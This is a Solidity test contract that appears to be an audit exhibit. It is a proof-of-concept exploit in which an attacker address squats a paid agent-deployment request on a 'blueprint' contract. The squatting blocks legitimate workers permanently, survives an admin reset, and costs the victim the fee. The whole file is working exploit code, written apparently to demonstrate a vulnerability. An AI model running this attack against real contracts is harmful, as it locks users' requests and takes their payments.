// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L11_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant WORKER1 = address(0x1111);
    address constant WORKER2 = address(0x2222);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
    }

    function _createRequest1() private returns (bytes32 pid, bytes32 rid) {
        pid = keccak256("project1");
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal1", "server1");
    }

    function _createPaidRequest2() private returns (bytes32 pid, bytes32 rid) {
        pid = keccak256("project2");
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(USER);
        rid = blueprint.createAgentWithToken(pid, "proposal2", address(0), "server2", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setupPayment();
        mockToken.mint(USER, 1000e18);

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        (bytes32 pid1, bytes32 rid1) = _createRequest1();
        (bytes32 pid2, bytes32 rid2) = _createPaidRequest2();

        // Before probe: a legitimate worker claims request1 successfully.
        vm.startPrank(WORKER1);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        vm.stopPrank();
        assertTrue(okBefore, "before probe should succeed");

        // Attack: attacker squats request2 and never deploys.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // After probe: a fresh legitimate worker cannot claim request2.
        vm.startPrank(WORKER2);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        vm.stopPrank();
        assertFalse(okAfter, "after probe should revert");

        // Permanent lock: the real worker cannot submit proof for the squatted request.
        vm.startPrank(WORKER2);
        vm.expectRevert();
        blueprint.submitProofOfDeployment(pid2, rid2, "proof");
        vm.stopPrank();

        // Admin-only resetAgentCreationStatus does not unlock the request.
        blueprint.resetAgentCreationStatus(USER, 0);
        vm.startPrank(WORKER2);
        vm.expectRevert();
        blueprint.submitDeploymentRequest(pid2, rid2);
        vm.stopPrank();

        // Victim paid the fee and received no deployment.
        assertEq(mockToken.balanceOf(USER), 900e18, "victim fee should be lost");
    }
}
